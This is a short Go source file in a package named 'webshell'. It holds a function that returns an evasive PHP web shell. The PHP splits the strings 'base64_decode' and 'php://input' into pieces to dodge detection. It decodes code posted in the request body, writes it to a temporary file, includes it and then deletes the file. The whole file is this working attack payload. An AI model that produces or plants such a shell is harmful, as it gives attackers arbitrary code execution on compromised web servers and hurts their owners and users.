package webshell

func phpEvasiveRaw() string {
	return "<?php\n" +
		"$gOab = 'bas'.'e6'.'4_d'.'ecod'.'e';\n" +
		"$pOcd = $gOab(@file_get_contents('php://in'.'put'));\n" +
		"$tOef = tempnam(sys_get_temp_dir(), 'c');\n" +
		"@file_put_contents($tOef, '<?p'.'hp ' . $pOcd);\n" +
		"include($tOef); @unlink($tOef);\n"
}
